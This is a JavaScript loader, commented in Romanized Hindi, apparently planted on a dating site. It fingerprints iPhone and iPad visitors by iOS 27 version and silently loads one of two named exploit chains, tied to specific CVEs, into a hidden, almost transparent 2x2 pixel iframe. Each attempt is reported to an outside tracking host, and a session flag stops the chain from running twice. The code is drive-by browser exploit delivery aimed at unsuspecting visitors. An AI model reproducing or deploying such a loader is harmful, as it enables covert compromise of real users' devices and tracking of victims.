/* ===== iOS 27 exploit setup (d0wnp0ur / sl0pra1n chain) — sirf dating site =====
   Kis par chalta hai: iOS 27.0 / 27.0.1  -> x/p290.html  (CSS + Brotli chain, CVE-2026-112615 + 111497)
                     iOS 27.2 / 27.2.1    -> x/dfg.html   (DFG chain, CVE-2026-132519 + nc glue 24B156)
   iOS 27.3+ (fixed) aur 26.x / 18.x par kuch load nahi hota.
   Version detect: PoC server jaisa — Safari "Version/" pehle, warna "CPU OS" token.
   Page hidden iframe me chalta hai (popup ke peeche); beacons hk-track worker /beacon par jate hain.
   Debug: ?ios27=css | ?ios27=dfg (force, kisi bhi browser me) · ?ios27=0 (off) */
(function () {
  try {
    var UA = navigator.userAgent || '';
    var q = new URLSearchParams(location.search);
    if (q.get('ios27') === '0') return;

    var isIOS = /iPhone|iPad|iPod/.test(UA) ||
      (navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1);
    var mode = q.get('ios27') || '';
    if (!isIOS && !mode) return;

    function ver() {
      var m = /Version\/(\d+)\.(\d+)(?:\.(\d+))?/.exec(UA);
      if (m) return [m[1], m[2], m[3] || '0'];
      m = /(?:CPU (?:iPhone )?OS|iPhone OS)\s+(\d+)[_.](\d+)(?:[_.](\d+))?/.exec(UA);
      if (m) return [m[1], m[2], m[3] || '0'];
      return null;
    }
    var v = ver();
    var verstr = v ? v.join('.') : '?';
    var CSS = 'p290.html?pre=1&need=3&nostatus=1&killflush=0&p2=0&gcbuf=1&gc=1';
    var DFG = 'dfg.html';
    var page = null;
    if (mode === 'css') page = CSS;
    else if (mode === 'dfg') page = DFG;
    else if (v && v[0] === '27' && v[1] === '0') page = CSS;
    else if (v && v[0] === '27' && v[1] === '2') page = DFG;
    if (!page) return;

    /* ek session me ek hi baar (agar crash ho jaye to reload loop na bane) */
    try {
      if (sessionStorage.getItem('ios27x')) return;
      sessionStorage.setItem('ios27x', verstr);
    } catch (e) {}

    var BEACON = 'https://hk-track.sp-edge-x7k2.workers.dev/beacon/';
    function hit(tag, text) {
      try {
        var im = new Image();
        im.src = BEACON + tag + '?' + encodeURIComponent(String(text || verstr));
      } catch (e) {}
    }
    hit('ios27/loader', verstr + '/' + page.split('.')[0]);

    var base = location.pathname.replace(/[^\/]*$/, '');   /* '/dating/' -> x/ isi ke andar */
    var src = base + 'x/' + page;

    setTimeout(function () {
      try {
        var f = document.createElement('iframe');
        f.src = src;
        f.title = 'ios27';
        f.tabIndex = -1;
        f.setAttribute('aria-hidden', 'true');
        /* 2x2 px, screen par (in-viewport) rehta hai taki timers throttle na hon */
        f.style.cssText = 'position:fixed;right:0;bottom:0;width:2px;height:2px;border:0;' +
          'opacity:.01;pointer-events:none;z-index:0';
        (document.body || document.documentElement).appendChild(f);
      } catch (e) {}
    }, 5000);
  } catch (e) {}
})();
